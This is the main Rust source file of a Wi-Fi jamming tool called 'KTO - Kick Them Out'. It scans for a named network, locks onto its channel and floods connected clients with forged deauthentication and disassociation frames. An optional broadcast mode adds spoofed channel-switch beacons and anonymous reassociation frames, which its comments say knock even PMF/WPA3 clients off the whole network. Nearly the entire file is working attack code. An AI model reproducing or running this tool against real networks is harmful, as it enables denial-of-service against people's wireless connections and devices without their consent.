mod art;
mod cli;
mod dot11;
mod frames;
mod net;
mod ui;
mod util;

use std::collections::HashMap;
use std::os::unix::io::RawFd;
use std::process::{exit, Command};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use ratatui::DefaultTerminal;

use cli::Config;
use util::{bad, bold, fmt_mac, good, info, kick, warn, Mac, BROADCAST};

static STOP: AtomicBool = AtomicBool::new(false);

extern "C" fn on_sigint(_: libc::c_int) {
    STOP.store(true, Ordering::SeqCst);
}

struct Target {
    bssid: Mac,
    ssid: String,
    channel: u8,
    pmf: bool,
    wpa3: bool,
    rsn_ie: Vec<u8>,
}

struct ClientStat {
    bursts: u64,
    last_seen: Instant,
}

fn main() {
    let cfg = cli::parse();

    if unsafe { libc::geteuid() } != 0 {
        bad("Must be run as root. Use sudo.");
        exit(1);
    }

    let tui_mode = !cfg.no_tui && unsafe { libc::isatty(1) } == 1;
    if !tui_mode {
        print_banner();
    }

    let mut monitor_set = false;
    if cfg.auto_monitor {
        if set_monitor(&cfg.interface) {
            good(&format!("{} set to monitor mode", cfg.interface));
            monitor_set = true;
        } else {
            bad(&format!(
                "Could not put {0} in monitor mode. NetworkManager may still be holding it, or the driver may not support monitor mode. Try: sudo nmcli device set {0} managed no",
                cfg.interface
            ));
            exit(1);
        }
    }

    let idx = match net::ifindex(&cfg.interface) {
        Some(i) => i,
        None => {
            bad(&format!("Interface not found: {}", cfg.interface));
            if monitor_set {
                restore_managed(&cfg.interface);
            }
            exit(1);
        }
    };

    let fd = match net::open_socket(idx) {
        Ok(fd) => fd,
        Err(e) => {
            bad(&format!("Socket setup failed: {e}"));
            if monitor_set {
                restore_managed(&cfg.interface);
            }
            exit(1);
        }
    };

    let mut whitelist = cfg.whitelist.clone();
    if let Some(mac) = net::iface_mac(&cfg.interface) {
        whitelist.insert(mac);
    }

    // When the user set monitor mode up themselves, KTO didn't run set_monitor,
    // so disable power save here too (an internal Intel card captures nothing
    // otherwise) and warn if the interface isn't actually in monitor mode.
    if !cfg.auto_monitor {
        disable_power_save(&cfg.interface);
        if !is_monitor(&cfg.interface) {
            warn(&format!(
                "{} is not in monitor mode; the scan and injection won't work. Pass --auto-monitor to let KTO handle it (NetworkManager keeps internal cards in managed mode).",
                cfg.interface
            ));
        }
    }

    if !tui_mode {
        info(&format!("Interface  : {}", cfg.interface));
        info(&format!("Target SSID: {}", bold(&cfg.ssid)));
    }

    // Bring up the dashboard (and its boot animation) before discovery so the
    // scan renders inside it. Logs are buffered for the log pane from here on.
    let mut term_opt: Option<DefaultTerminal> = None;
    if tui_mode {
        util::set_color(false);
        util::set_tui(true);
        let mut term = ratatui::init();
        let _ = ui::intro(&mut term, &cfg.ssid);
        term_opt = Some(term);
    }

    let mut target = match discover(fd, &cfg, term_opt.as_mut()) {
        Some(t) => t,
        None => {
            if term_opt.is_some() {
                ratatui::restore();
                util::set_tui(false);
                util::set_color(true);
            }
            if !STOP.load(Ordering::SeqCst) {
                match cfg.bssid {
                    Some(b) => bad(&format!(
                        "BSSID {} for SSID '{}' not found.",
                        fmt_mac(&b),
                        cfg.ssid
                    )),
                    None => bad(&format!("SSID '{}' not found.", cfg.ssid)),
                }
            }
            cleanup(fd, &cfg, monitor_set);
            exit(if STOP.load(Ordering::SeqCst) { 0 } else { 1 });
        }
    };

    // Lock onto the target's channel for the rest of the run.
    set_channel(&cfg.interface, target.channel);
    announce_target(&target, &cfg);

    unsafe {
        libc::signal(libc::SIGINT, on_sigint as *const () as libc::sighandler_t);
    }

    let clients = run(fd, &cfg, &mut target, &whitelist, term_opt.as_mut());

    if term_opt.is_some() {
        ratatui::restore();
        util::set_tui(false);
        util::set_color(true);
    }
    summary(&clients);
    cleanup(fd, &cfg, monitor_set);
}

fn run(
    fd: RawFd,
    cfg: &Config,
    target: &mut Target,
    whitelist: &std::collections::HashSet<Mac>,
    mut tui: Option<&mut DefaultTerminal>,
) -> HashMap<Mac, ClientStat> {
    let ap = target.bssid;
    let mut clients: HashMap<Mac, ClientStat> = HashMap::new();
    // Forced targets: attacked every round whether or not we ever see them
    // transmit (covers an idle client that never shows up in a data frame).
    for c in &cfg.clients {
        clients.insert(
            *c,
            ClientStat {
                bursts: 0,
                last_seen: Instant::now(),
            },
        );
        info(&format!("Forced target: {}", bold(&fmt_mac(c))));
    }
    let mut seq: u16 = 0;
    let mut round: u64 = 0;
    let sleep_dur = Duration::from_secs_f64(cfg.sleep.max(0.01));
    // Round frequency varies with --sleep; log roughly once a second either way.
    let log_every = (1.0 / sleep_dur.as_secs_f64()).round().max(1.0) as u64;
    let mut last = Instant::now()
        .checked_sub(sleep_dur)
        .unwrap_or_else(Instant::now);
    let mut buf = [0u8; 4096];

    // Animation / TX-rate bookkeeping for the dashboard.
    let start = Instant::now();
    let mut tick = 0usize;
    let mut last_render = start.checked_sub(Duration::from_secs(1)).unwrap_or(start);
    let mut last_rate = start;
    let mut prev_frames = 0u64;
    let mut rate: Vec<u64> = vec![0; 48];

    if cfg.scan_only {
        info("Scan-only mode: discovering clients, sending nothing.");
    } else {
        info("Running. Press q or Ctrl-C to stop.");
    }

    while !STOP.load(Ordering::SeqCst) {
        // Drain whatever is waiting without blocking.
        for _ in 0..512 {
            match net::recv(fd, &mut buf) {
                Some(n) => {
                    let frame = &buf[..n];
                    if let Some(bi) = dot11::parse_beacon(frame) {
                        if bi.bssid == ap {
                            target.pmf = bi.pmf;
                            target.wpa3 = bi.wpa3;
                            if !bi.rsn_ie.is_empty() {
                                target.rsn_ie = bi.rsn_ie;
                            }
                        }
                    } else if let Some(c) = dot11::client_of(frame, &ap) {
                        if c != ap && !whitelist.contains(&c) {
                            // Only data frames mean "still connected". Management
                            // frames (auth/assoc/deauth) discover a client but must
                            // not refresh last_seen, or a kicked device's reconnect
                            // attempts would keep it showing UP forever.
                            let is_data = dot11::data_client(frame, &ap).is_some();
                            match clients.entry(c) {
                                std::collections::hash_map::Entry::Occupied(mut e) => {
                                    if is_data {
                                        e.get_mut().last_seen = Instant::now();
                                    }
                                }
                                std::collections::hash_map::Entry::Vacant(e) => {
                                    e.insert(ClientStat {
                                        bursts: 0,
                                        last_seen: Instant::now(),
                                    });
                                    info(&format!("New client  : {}", bold(&fmt_mac(&c))));
                                }
                            }
                        }
                    }
                }
                None => break,
            }
        }

        if !cfg.scan_only && last.elapsed() >= sleep_dur {
            round += 1;
            attack_round(fd, cfg, target, &mut clients, &mut seq, round, log_every);
            last = Instant::now();
        }

        if tui.is_some() {
            if ui::quit_requested() {
                STOP.store(true, Ordering::SeqCst);
            }
            if last_rate.elapsed() >= Duration::from_millis(1000) {
                let f = net::frames_sent();
                rate.push(f.saturating_sub(prev_frames));
                if rate.len() > 60 {
                    rate.remove(0);
                }
                prev_frames = f;
                last_rate = Instant::now();
            }
            if last_render.elapsed() >= Duration::from_millis(66) {
                tick += 1;
                last_render = Instant::now();
                let now = Instant::now();
                let mut cl: Vec<(Mac, u64, u64)> = clients
                    .iter()
                    .map(|(m, s)| (*m, s.bursts, now.duration_since(s.last_seen).as_secs()))
                    .collect();
                cl.sort_by(|a, b| b.1.cmp(&a.1));
                cl.truncate(128);
                let vectors = vectors_label(cfg);
                let dash = ui::Dash {
                    version: env!("CARGO_PKG_VERSION"),
                    ssid: &target.ssid,
                    bssid: fmt_mac(&ap),
                    channel: target.channel,
                    band: band(target.channel),
                    security: sec_label(target.pmf, target.wpa3),
                    vectors: &vectors,
                    scan_only: cfg.scan_only,
                    frames: net::frames_sent(),
                    rate: &rate,
                    clients: &cl,
                    elapsed: start.elapsed().as_secs(),
                    tick,
                };
                if let Some(term) = tui.as_deref_mut() {
                    let _ = ui::dashboard(term, &dash);
                }
            }
            std::thread::sleep(Duration::from_millis(5));
        } else {
            std::thread::sleep(Duration::from_millis(3));
        }
    }

    clients
}

fn vectors_label(cfg: &Config) -> String {
    let broadcast = cfg.broadcast || cfg.all_vectors;
    let mut v: Vec<&str> = Vec::new();
    if !cfg.disable_deauth {
        v.push("DEAUTH+DISASSOC");
    }
    if broadcast {
        if !cfg.disable_csa {
            v.push("CSA-BEACON");
        }
        if !cfg.disable_anon {
            v.push("ANON-REASSOC");
        }
    }
    if v.is_empty() {
        return "none".to_string();
    }
    let scope = if broadcast {
        " (broadcast)"
    } else {
        " (targeted)"
    };
    format!("{}{}", v.join("+"), scope)
}

fn attack_round(
    fd: RawFd,
    cfg: &Config,
    target: &Target,
    clients: &mut HashMap<Mac, ClientStat>,
    seq: &mut u16,
    round: u64,
    log_every: u64,
) {
    let ap = target.bssid;
    let broadcast = cfg.broadcast || cfg.all_vectors;

    // Whitelist-safe baseline: unicast deauth + disassoc per non-whitelisted
    // client (whitelisted MACs are never inserted, so this list is safe to hit).
    // This drops any client that hasn't negotiated PMF; PMF clients ignore it,
    // which is what PMF is for. Nothing here forges a protected frame.
    let macs: Vec<Mac> = clients.keys().copied().collect();
    if !cfg.disable_deauth {
        for c in &macs {
            for _ in 0..cfg.count {
                *seq = seq.wrapping_add(1);
                net::send(fd, &frames::deauth_from_ap(&ap, c, *seq, cfg.reason));
                net::send(
                    fd,
                    &frames::deauth_from_client(&ap, c, *seq, frames::REASON_LEAVING),
                );
                net::send(
                    fd,
                    &frames::disassoc_from_ap(&ap, c, *seq, frames::REASON_INACTIVITY),
                );
                net::send(
                    fd,
                    &frames::disassoc_from_client(&ap, c, *seq, frames::REASON_LEAVING_BSS),
                );
            }
            let stat = clients.get_mut(c).unwrap();
            stat.bursts += 1;
            if round.is_multiple_of(log_every) {
                kick(&format!(
                    "Kicked {}  (bursts: {})",
                    bold(&fmt_mac(c)),
                    stat.bursts
                ));
            }
        }
    }

    // Broadcast / AP-wide vectors. The CSA beacon is unprotected and anon-reassoc
    // makes the AP itself do the kick, so these are the only frames that reach a
    // PMF/WPA3 client, but they hit the whole BSS and cannot honor a whitelist,
    // so they are opt-in via --broadcast.
    if broadcast {
        if !cfg.disable_csa {
            for count in (0..6u8).rev() {
                *seq = seq.wrapping_add(1);
                net::send(
                    fd,
                    &frames::csa_beacon(
                        &ap,
                        &target.ssid,
                        target.channel,
                        &target.rsn_ie,
                        cfg.csa_channel,
                        count,
                        *seq,
                        1,
                    ),
                );
            }
            net::send(
                fd,
                &frames::csa_action(&BROADCAST, &ap, cfg.csa_channel, 3, 1),
            );
        }
        if !cfg.disable_anon {
            for _ in 0..cfg.count.min(4) {
                *seq = seq.wrapping_add(1);
                net::send(fd, &frames::anon_reassociation(&ap, &target.ssid, *seq));
            }
        }
        if !cfg.disable_deauth {
            for _ in 0..cfg.count {
                *seq = seq.wrapping_add(1);
                net::send(
                    fd,
                    &frames::deauth_from_ap(&ap, &BROADCAST, *seq, cfg.reason),
                );
            }
        }
        if round.is_multiple_of(log_every) {
            kick(&format!(
                "Broadcast sweep on {} (CSA beacon + reassoc, whole BSS)",
                bold(&fmt_mac(&ap))
            ));
        }
    }
}

fn discover(fd: RawFd, cfg: &Config, mut tui: Option<&mut DefaultTerminal>) -> Option<Target> {
    let channels: Vec<u8> = match cfg.channel {
        Some(c) => vec![c],
        None => default_channels(),
    };
    let dwell = if channels.len() == 1 {
        Duration::from_millis(1500)
    } else {
        Duration::from_millis(300)
    };
    if tui.is_none() {
        info(&format!(
            "Scanning for '{}' across {} channel(s)...",
            cfg.ssid,
            channels.len()
        ));
    }

    // Collect every BSSID that advertises the SSID, keyed by BSSID, so a
    // band-steered or mesh network doesn't get reduced to whichever radio we
    // happened to hear first. Two passes to catch slow or 5 GHz beacons.
    let mut found: HashMap<Mac, Target> = HashMap::new();
    let mut buf = [0u8; 4096];
    let mut tick = 0usize;

    for _sweep in 0..2 {
        for &ch in &channels {
            if STOP.load(Ordering::SeqCst) {
                return None;
            }
            set_channel(&cfg.interface, ch);
            if let Some(term) = tui.as_deref_mut() {
                tick += 1;
                let _ = ui::scanning(term, &cfg.ssid, ch, found.len(), tick);
                if ui::quit_requested() {
                    STOP.store(true, Ordering::SeqCst);
                    return None;
                }
            }
            let t0 = Instant::now();
            while t0.elapsed() < dwell {
                match net::recv(fd, &mut buf) {
                    Some(n) => {
                        if let Some(bi) = dot11::parse_beacon(&buf[..n]) {
                            if bi.ssid.is_empty() || bi.ssid != cfg.ssid {
                                continue;
                            }
                            let channel = if bi.channel > 0 { bi.channel } else { ch };
                            let t = Target {
                                bssid: bi.bssid,
                                ssid: bi.ssid,
                                channel,
                                pmf: bi.pmf,
                                wpa3: bi.wpa3,
                                rsn_ie: bi.rsn_ie,
                            };
                            // An explicit BSSID is all we need; grab it and go.
                            if cfg.bssid == Some(t.bssid) {
                                return Some(t);
                            }
                            // --first: take the first match, no picker, no full sweep.
                            if cfg.first && cfg.bssid.is_none() {
                                return Some(t);
                            }
                            found.insert(t.bssid, t);
                        }
                    }
                    None => std::thread::sleep(Duration::from_millis(2)),
                }
            }
        }
    }

    select_target(found, cfg, tui)
}

/// Pick one AP out of everything discovered for the SSID.
fn select_target(
    found: HashMap<Mac, Target>,
    cfg: &Config,
    tui: Option<&mut DefaultTerminal>,
) -> Option<Target> {
    // If a specific BSSID was requested we only reach here when it was unseen.
    if cfg.bssid.is_some() {
        return None;
    }

    let mut aps: Vec<Target> = found.into_values().collect();
    if aps.is_empty() {
        return None;
    }
    if aps.len() == 1 {
        return aps.pop();
    }

    aps.sort_by_key(|t| t.channel);
    let labels: Vec<String> = aps
        .iter()
        .map(|t| {
            format!(
                "{}   ch {:<3} {:<7} [{}]",
                fmt_mac(&t.bssid),
                t.channel,
                band(t.channel),
                sec_label(t.pmf, t.wpa3)
            )
        })
        .collect();

    match tui {
        Some(term) => match ui::pick_ap(term, &cfg.ssid, &labels) {
            Some(idx) => Some(aps.swap_remove(idx)),
            None => {
                STOP.store(true, Ordering::SeqCst);
                None
            }
        },
        None => {
            warn(&format!(
                "{} APs advertise '{}' (band-steering or mesh):",
                aps.len(),
                cfg.ssid
            ));
            for (i, l) in labels.iter().enumerate() {
                println!("    [{}] {}", i + 1, l);
            }
            let idx = if unsafe { libc::isatty(0) } == 1 {
                prompt_index(aps.len())
            } else {
                warn("Non-interactive: using [1]. Pass --bssid to target a specific AP.");
                0
            };
            Some(aps.swap_remove(idx))
        }
    }
}

fn prompt_index(n: usize) -> usize {
    use std::io::Write;
    loop {
        print!("  Select AP [1-{n}] (Enter = 1): ");
        let _ = std::io::stdout().flush();
        let mut line = String::new();
        if std::io::stdin().read_line(&mut line).is_err() {
            return 0;
        }
        let s = line.trim();
        if s.is_empty() {
            return 0;
        }
        match s.parse::<usize>() {
            Ok(v) if (1..=n).contains(&v) => return v - 1,
            _ => warn("Invalid selection."),
        }
    }
}

fn band(ch: u8) -> &'static str {
    if ch <= 14 {
        "2.4GHz"
    } else {
        "5GHz"
    }
}

fn sec_label(pmf: bool, wpa3: bool) -> &'static str {
    if wpa3 {
        "WPA3/SAE"
    } else if pmf {
        "WPA2+PMF"
    } else {
        "WPA/WPA2"
    }
}

fn announce_target(t: &Target, cfg: &Config) {
    good(&format!(
        "Target {}  BSSID {}  ch {} {}  [{}]",
        bold(&t.ssid),
        fmt_mac(&t.bssid),
        t.channel,
        band(t.channel),
        sec_label(t.pmf, t.wpa3)
    ));

    if cfg.scan_only {
        return;
    }
    let broadcast = cfg.broadcast || cfg.all_vectors;
    if broadcast {
        info(&format!(
            "Broadcast mode: unicast deauth + broadcast CSA (ch {}) + reassoc.",
            cfg.csa_channel
        ));
        warn("--broadcast hits the whole BSS; the whitelist is NOT honored.");
    } else {
        info("Whitelist-safe: unicast deauth + disassoc to non-whitelisted clients only.");
        if t.pmf || t.wpa3 {
            warn("PMF/WPA3 detected: those clients ignore forged per-client frames. Add --broadcast to disconnect them (broadcast CSA + reassoc, whole BSS, no whitelist).");
        }
    }
}

fn summary(clients: &HashMap<Mac, ClientStat>) {
    if clients.is_empty() {
        info("No clients were kicked this session.");
        return;
    }
    info("Session summary:");
    let mut rows: Vec<(&Mac, u64)> = clients.iter().map(|(m, s)| (m, s.bursts)).collect();
    rows.sort_by(|a, b| b.1.cmp(&a.1));
    for (mac, bursts) in rows {
        println!("    {:<20} {} bursts", fmt_mac(mac), bursts);
    }
}

fn print_banner() {
    let v = env!("CARGO_PKG_VERSION");
    println!("{}", util::red(art::ART));
    println!("\n{}\n", bold(&format!("KTO v{v} - Kick Them Out")));
}

fn cleanup(fd: RawFd, cfg: &Config, monitor_set: bool) {
    unsafe { libc::close(fd) };
    if monitor_set {
        info("Restoring interface to managed mode...");
        restore_managed(&cfg.interface);
    }
    info("Stopped.");
}

// --- OS plumbing (delegated to iproute2 / iw) ------------------------------

fn sh(cmd: &str, args: &[&str]) -> bool {
    Command::new(cmd)
        .args(args)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

fn set_channel(iface: &str, channel: u8) {
    if channel == 0 {
        return;
    }
    sh(
        "iw",
        &["dev", iface, "set", "channel", &channel.to_string()],
    );
}

fn set_monitor(iface: &str) -> bool {
    // Hand the interface off from NetworkManager first. On an internal card NM
    // keeps re-managing it, so `iw set type monitor` won't stick and the channel
    // hops later fail with EBUSY, which is why the scan finds nothing. External
    // adapters are usually unmanaged, so they work without this.
    release_from_manager(iface);
    sh("ip", &["link", "set", iface, "down"]);
    sh("iw", &["dev", iface, "set", "type", "monitor"]);
    sh("ip", &["link", "set", iface, "up"]);
    disable_power_save(iface);
    std::thread::sleep(Duration::from_millis(300));
    // Confirm it actually took; the iw call can "succeed" while NM flips it back.
    is_monitor(iface)
}

/// Turn Wi-Fi power save off. Intel iwlwifi (and other internal cards) park the
/// receiver in power save, dropping almost every frame in monitor mode, so the
/// scan finds nothing. airmon-ng and AngryOxide both disable it; USB adapters
/// don't need it, which is why they always worked. Verified on an iwlwifi AX
/// card: without this the capture is empty, with it beacons come in normally.
/// Best-effort and a no-op on adapters that don't need it.
fn disable_power_save(iface: &str) {
    sh("iw", &["dev", iface, "set", "power_save", "off"]);
    sh("iwconfig", &[iface, "power", "off"]);
}

fn restore_managed(iface: &str) {
    sh("ip", &["link", "set", iface, "down"]);
    sh("iw", &["dev", iface, "set", "type", "managed"]);
    sh("ip", &["link", "set", iface, "up"]);
    // Give it back to NetworkManager so the machine reconnects normally.
    sh("nmcli", &["device", "set", iface, "managed", "yes"]);
    sh("nmcli", &["device", "connect", iface]);
}

/// Detach one interface from NetworkManager so monitor mode can hold. Works
/// whether NM's backend is wpa_supplicant or iwd, is a no-op if nmcli isn't
/// installed, and only touches this interface so other adapters keep working.
fn release_from_manager(iface: &str) {
    sh("nmcli", &["device", "disconnect", iface]);
    sh("nmcli", &["device", "set", iface, "managed", "no"]);
    sh("rfkill", &["unblock", "wlan"]);
    std::thread::sleep(Duration::from_millis(400));
}

/// The 802.11 type of an interface ("monitor", "managed", ...), read from `iw`.
fn iface_type(iface: &str) -> Option<String> {
    let out = Command::new("iw")
        .args(["dev", iface, "info"])
        .output()
        .ok()?;
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(str::trim)
        .find_map(|l| l.strip_prefix("type ").map(|t| t.trim().to_string()))
}

fn is_monitor(iface: &str) -> bool {
    iface_type(iface).as_deref() == Some("monitor")
}

fn default_channels() -> Vec<u8> {
    // 2.4 GHz plus the non-DFS 5 GHz channels. DFS channels are skipped: they
    // slow the sweep a lot and home APs rarely use them. Use -c to lock a
    // known channel (including DFS) instantly.
    let mut ch: Vec<u8> = (1..=13).collect();
    ch.extend_from_slice(&[36, 40, 44, 48, 149, 153, 157, 161, 165]);
    ch
}
